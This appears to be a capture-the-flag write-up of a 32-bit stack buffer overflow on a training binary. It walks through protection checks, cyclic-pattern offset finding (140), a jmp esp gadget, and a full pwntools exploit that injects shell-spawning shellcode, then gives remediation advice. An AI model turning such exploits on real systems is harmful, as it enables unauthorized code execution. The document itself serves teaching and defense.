# Buffer Overflow — 32-bit Stack Smash → `jmp esp` → Shell

**Category:** Binary exploitation / pwn (stack-based buffer overflow)
**Target:** `/opt/target_binary` — 32-bit (i386) Linux ELF, served by the Buffer Overflow Learning Platform (`termBuffer`)
**Technique:** Classic return-to-`jmp esp` (ret2esp) with inline shellcode
**Result:** Overwrote the saved return address, redirected EIP to a `jmp esp` gadget, and executed `execve("/bin/sh")` for an interactive shell — all 9 steps completed.

---

## 1. Summary

The target is a 32-bit binary reachable through a debug menu. Option 2 (`func_block_verification`) runs a `strcpy` that copies an over-long source into a 128-byte stack buffer, overflowing the saved return address.

The binary makes exploitation straightforward: **no stack canary, no PIE, and an executable stack with RWX segments**. That means the saved return address can be overwritten directly, and shellcode placed on the stack can run in place. Rather than hardcode a volatile stack address, the exploit reuses a **`jmp esp`** instruction already present in the binary (in `func_trampoline`): overwrite the return address with that gadget, and the CPU jumps to wherever `ESP` points at return — exactly where the shellcode sits.

The build order is: find the offset to the saved return address with a cyclic pattern (**140**), point EIP at the `jmp esp` gadget (**`0x8049220`**), and append `shellcraft.sh()` so it lands at ESP (offset **144**) and executes.

---

## 2. Recon — the binary's protections

The platform's own `checksec` on `/opt/target_binary` shows why this is a textbook ret2esp target:

```
Arch:      i386-32-little
RELRO:     Partial RELRO
Stack:     No canary found
NX:        NX unknown - GNU_STACK missing
PIE:       No PIE (0x8048000)
Stack:     Executable
RWX:       Has RWX segments
Stripped:  No
```

Reading those lines together:

- **No canary** → nothing detects the stack smash; the saved return address is overwritable.
- **No PIE** (fixed load at `0x8048000`) → gadget addresses are static, so `jmp esp` has a reliable, hardcodable address.
- **Executable stack / RWX** → shellcode placed on the stack will execute.
- **Not stripped** → function names like `func_trampoline` and `func_block_verification` are available to locate the gadget and the vulnerable path.

**Reaching the bug:** send `42` to open the debug menu, then `2` to call `func_block_verification`, whose `strcpy` overflows a 128-byte buffer.

---

## 3. Confirm the overflow

A first blunt test — `b'A' * 200` sent into the vulnerable function — crashes the process with SIGSEGV, and the stack dump is wall-to-wall `0x41414141` (`"AAAA"`), confirming attacker control over the saved state:

![First crash: A*200 causes SIGSEGV with the stack full of 0x41414141](images/01-first-crash-a200.png)

```python
from pwn import *
p = process('/opt/target_binary')
p.sendline(b'42'); print(p.recv(timeout=1))   # debug menu
p.sendline(b'2')                               # -> func_block_verification
p.sendline(b'A' * 200)
p.recvall(timeout=3)
```

---

## 4. Find the exact offset to EIP

`b'A'*200` proves the crash but not *where* the return address sits. Swapping the padding for pwntools' **`cyclic(200)`** De Bruijn pattern makes every 4-byte window unique, so the value that lands in EIP maps back to a single offset. At the crash, `eip = 0x6261616b`:

![Cyclic pattern crash with eip = 0x6261616b in the register dump](images/02-cyclic-eip-control.png)

Feeding that value to `cyclic_find` yields the offset **140**:

```python
payload = cyclic(200)
...
print(cyclic_find(0x6261616b))   # -> 140
```

![cyclic_find(0x6261616b) prints 140](images/03-offset-140.png)

---

## 5. Key subtlety — EIP offset vs. ESP offset

A common trap here: **140 is the return-address (EIP) offset, not where ESP points after the return.** They differ by one pointer (4 bytes on 32-bit), because `ret` pops the 4-byte saved address and increments ESP. Verifying against the cyclic pattern:

![Stack layout clarification: offset 140 = EIP (kaab/0x6261616b), offset 144 = ESP (laab/0x6261616c)](images/04-eip-vs-esp-offsets.png)

```
offset 140 -> saved return address   (pattern 'kaab' = 0x6261616b)  <- EIP
offset 144 -> where ESP points after RET (pattern 'laab' = 0x6261616c) <- ESP
```

So the payload pads **140** bytes to reach EIP; the shellcode that follows the gadget address begins at **144**, which is exactly where ESP lands — the reason `jmp esp` works.

---

## 6. Find the `jmp esp` gadget

Instead of guessing a runtime stack address (which would fight ASLR), reuse an instruction already in the binary. `func_trampoline` contains `jmp esp` (opcode `\xff\xe4`); because there's no PIE, its address is fixed:

```python
from pwn import *
context.arch = 'i386'
elf = ELF('/opt/target_binary')
jmp_esp = next(elf.search(asm('jmp esp')))
print(hex(jmp_esp))   # -> 0x8049220
```

**Gadget: `0x8049220`.** Overwriting EIP with this makes execution land at `ESP` at return time — wherever the stack happens to be — sidestepping stack ASLR entirely.

---

## 7. Final exploit — own EIP, land in shellcode

Assemble the pieces: 140 bytes of padding → the `jmp esp` gadget in EIP → `shellcraft.sh()` shellcode, which the gadget drops into at ESP (offset 144).

```python
from pwn import *
context.arch = 'i386'                         # 32-bit target

p = process('/opt/target_binary')

# --- navigate to the vulnerable function ---
p.sendline(b'42')                             # debug menu
p.recv(timeout=1)
p.sendline(b'2')                              # option 2 -> func_block_verification
p.recv(timeout=1)

# --- build payload ---
offset    = 140                               # bytes to the saved return address (EIP)
jmp_esp   = 0x8049220                          # jmp esp gadget in func_trampoline
shellcode = asm(shellcraft.sh())              # execve('/bin/sh')

payload  = b'A' * offset                       # pad to EIP
payload += p32(jmp_esp)                        # EIP -> jmp esp
payload += shellcode                           # lands at ESP (offset 144) and runs

p.sendline(payload)
p.interactive()                                # drop into the shell
```

Running it completes all nine steps — the exploit sends the payload and the process hands back a shell:

![Challenge Complete, 9/9 steps, with the final exploit script and output](images/05-final-exploit-complete.png)

The platform pops its interactive shell with a `$` prompt:

![Shell Access Granted — interactive shell with a $ prompt](images/06-shell-access-granted.png)

> `$ cat CONGRATULATIONS.txt` → *"Congratulations! You have successfully buffer overflowed the binary! You have solved this challenge and have been awarded completion in your badge."*

In the game world, the challenge resolves at the Buffer Overflow terminal:

![In-game aftermath at the Buffer Overflow terminal](images/07-challenge-aftermath.png)

---

## 8. Recovered values

| Item | Value |
|---|---|
| Vulnerable path | `42` (debug menu) → `2` (`func_block_verification`) |
| Overflowed buffer | 128 bytes, via `strcpy` of an over-long source |
| EIP (return address) offset | **140** (`cyclic_find(0x6261616b)`) |
| ESP offset (shellcode lands here) | **144** (`0x6261616c`) |
| `jmp esp` gadget | **`0x8049220`** (in `func_trampoline`) |
| Payload | `b'A'*140 + p32(0x8049220) + asm(shellcraft.sh())` |
| Result | `execve("/bin/sh")` → interactive shell, 9/9 steps |

---

## 9. Key takeaways & remediation

- **The protections are the vulnerability.** No canary + no PIE + executable stack is the full enabling set. Modern builds should compile with stack canaries (`-fstack-protector-strong`), PIE/ASLR (`-fPIE -pie`), and a non-executable stack (`-z noexecstack` / proper `GNU_STACK`) — any one of these would have broken this exploit as written.
- **`jmp esp` beats hardcoded stack addresses.** Reusing an in-binary gadget to reach `ESP` neutralizes stack ASLR. With PIE enabled, the gadget address itself would be randomized, removing the static `0x8049220`.
- **Don't `strcpy` into a fixed buffer.** The root cause is an unbounded copy; use length-bounded operations (`strncpy`/`snprintf` with correct sizes) and validate input length before the copy.
- **Measure offsets, don't guess.** `cyclic` / `cyclic_find` turn a crash address into an exact offset, and distinguishing the EIP offset (140) from the ESP offset (144) was the step that made the payload line up — one pointer's difference is easy to get wrong.

---